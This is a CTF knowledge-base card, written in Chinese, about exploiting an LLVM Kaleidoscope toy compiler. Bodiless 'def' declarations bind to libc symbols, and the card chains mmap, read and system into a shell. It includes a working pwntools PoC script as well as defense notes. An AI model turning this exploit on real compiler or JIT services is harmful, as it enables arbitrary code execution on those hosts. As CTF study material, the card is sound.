---
id: ctf-pwn-compiler-vm-kaleidoscope-bodiless-def-libc-symbol-system
title: 万花筒：LLVM Kaleidoscope 编译器类 VM 用同名无 body 函数声明把 def 解析到 libc 符号，mmap+read 写 /bin/sh 后调 system
type: scenario
domain: ctf
path: ctf/pwn
technique: compiler-vm-kaleidoscope-bodiless-def-libc-symbol
tags:
- ctf
- pwn
- vm
- compiler
- llvm
- kaleidoscope
- jit
- libc-symbol
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-23'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1012
  verified_at: '2026-12-09T22:06:53+08:00'
  notes: 已对照原文核对：llvmcookbook Kaleidoscope toy 编译器、def/extern/if 关键字、未定义函数报 Unknown function referenced、无 body 同名 def（def system(a);）首次调用报 Unknown unary operator 之后可解析到 libc 符号、mmap 固定地址 + read 写 /bin/sh + system 脚本与原文一致；已将 gettokin 修正为原文的 gettok；原文无版本未设 affected_versions；未执行 PoC
url: /docs/ctf/pwn/ctf-pwn-compiler-vm-kaleidoscope-bodiless-def-libc-symbol-system/
draft: false
kb_aliases:
- 2019 万花筒
- Kaleidoscope pwn
- LLVM toy 编译器 pwn
- def system(a);
- 编译器类 VMPwn
---

## 一句话结论

当 CTF 题把 LLVM Kaleidoscope 教程里的 toy 语言编译器直接暴露给选手时，用不带 body 的 `def 函数名(参数);` 声明一个与 libc 同名的函数（如 `def system(a);`），编译器/JIT 会把该名字解析到进程里已有的 libc 符号；于是可以按 `mmap(固定地址) → read(0, 该地址, n) → 写入 /bin/sh → system(该地址)` 的顺序直接调用库函数拿 shell。

## 原理

- **题目形态**：程序基于 llvmcookbook 的 Kaleidoscope 示例实现了一个小型编译器，接收 `def/extern/if` 等关键字形式的源码，解析后经 LLVM JIT 执行；`gettok` 里定义的标识符决定了词法划分。
- **函数解析缺陷**：直接引用未定义的函数会报 `Error: Unknown function referenced`；但如果先写一个**没有 body 的同名 def 声明**（`def system(a);`），该名字会被当成外部函数声明保留下来。第一次调用会报 `Error: Unknown unary operator`，之后再次调用即可解析到进程动态符号表里的同名 libc 函数并真正执行。
- **为什么能打到 libc**：JIT 执行外部函数调用时按符号名在宿主进程里解析（题目进程本身加载了 libc），因此 `mmap/read/system` 这些动态符号都可被“声明”出来；编译器没有对可解析符号做白名单，等价于给了攻击者任意调用进程内已有函数的能力。
- **拿 shell 的实现**：先用 `def mmap(a b c d e f);` 声明并调用 `mmap(0x10000,0x1000,3,34,0,0)`（3=PROT_READ|PROT_WRITE，34=MAP_PRIVATE|MAP_ANONYMOUS），把一块固定低地址映射出来；再 `def read(a b c);` 后 `read(0,65536,20)` 从标准输入把 `/bin/sh` 写进该地址；最后 `def system(a);` 后 `system(65536)` 执行。
- **踩坑点**：每种符号第一次调用都会报 `Error: Unknown unary operator`（解析器把无 body 声明与调用绑定的方式不完整），需要“先调用一次失败、再调用一次成功”的节奏；原 PoC 里 `mmap(1,1,1,1,1,1)`、`read(1,1,1)`、`system(0)` 就是这类预热调用。
- **为什么是“编译器类 VMPwn”**：与汇编指令模拟型的 VM 不同，这类题面是高级语言源码，攻击面在“语言实现/编译器后端的符号解析与内存模型”，没有固定的指令级套路，需要针对题目实现找解析缺陷。

## 触发条件

- 目标是一个接收攻击者源码并 JIT 执行的小型编译器/解释器（LLVM Kaleidoscope 及其变体最典型），进程内链接 libc。
- 语言实现允许“无 body 的函数声明”，且对函数名不做白名单、JIT 解析时按名字绑定到宿主符号。
- 攻击者可控制源码输入；需要固定地址 mmap 才能把字符串地址作为常量传给 system（原题 mmap 提示地址 0x10000 可用）。
- 目标 libc 有 `mmap/read/system` 等符号（Linux 常规环境均满足）。

## 利用步骤

1. 确认题面语言关键字与函数声明语法（`def name(args);` 无 body），试触发 `Unknown function referenced` / `Unknown unary operator` 判断符号解析行为。
2. 声明并预热 `mmap`：`def mmap(a b c d e f);` 后 `mmap(1,1,1,1,1,1);` 触发第一次错误；随后 `mmap(0x10000,0x1000,3,34,0,0);` 映射固定地址。
3. 声明并预热 `read`，`read(0,65536,20);` 从 stdin 写入 `/bin/sh`。
4. 声明并预热 `system`，`system(65536);` 执行 `/bin/sh` 拿 shell。
5. 若 mmap 提示地址不可用，可改用 `brk`/固定 bss 地址或先泄露栈/堆地址，再声明 `system` 调用。

## PoC

原文交互脚本（万花筒）：

```python
p.recvuntil("ready> ")
p.sendline("def mmap(a b c d e f);")
p.recvuntil("ready> ")
p.sendline("mmap(1,1,1,1,1,1);")
p.recvuntil("ready> ")
p.sendline("def read(a b c);")
p.recvuntil("ready> ")
p.sendline("read(1,1,1);")
p.recvuntil("ready> ")
p.sendline("mmap(0x10000,0x1000,3,34,0,0);")
p.recvuntil("ready> ")
p.recvuntil("ready> ")
p.sendline("read(0,65536,20);")
p.recvuntil("ready> ")
p.sendline("/bin/sh")
p.recvuntil("ready> ")
p.sendline("def system(a);")
p.recvuntil("ready> ")
p.sendline("system(0);")
p.recvuntil("ready> ")
p.sendline("system(65536);")
p.interactive()
```

## 变体与关联

- 变体：同类 toy 编译器若支持 `extern`，可直接 `extern system(a);` 声明；本卡的关键是“无 body 声明被当作外部符号”的容错路径。
- 变体：不能直接映射固定地址时，可声明 `malloc`/`gets` 等函数在堆上构造字符串，再把返回指针传给 `system`。
- 关联：[[ctf-pwn-llvm-pass-satool-heap-list-stealkey-leak-fakekey-onegadget]]、[[ctf-pwn-llvm-pass-signed-char-weaponlist-negative-index-pointer-overwrite]]（同为 LLVM 生态 pwn，但那两张是 Pass/IR 层面的内存破坏，本题是 toy 语言的符号解析缺陷）；[[ctf-pwn-compiler-vm-boom1-localvar-address-arith-freehook]]（同为编译器类 VM，靠变量地址算术打 hook）。

## 检测与防御

- 出题/防御视角：语言实现必须对可调用符号做白名单（只允许题目定义的函数），禁止无 body 声明直接绑定宿主动态符号。
- JIT 符号解析应限制在题目自己的运行库范围，不能落到 libc；也可用 seccomp 限制 execve 兜底。
- 对 mmap 固定低地址做限制（vm.mmap_min_addr 调高、禁用 MAP_FIXED 类能力）可提高利用门槛。
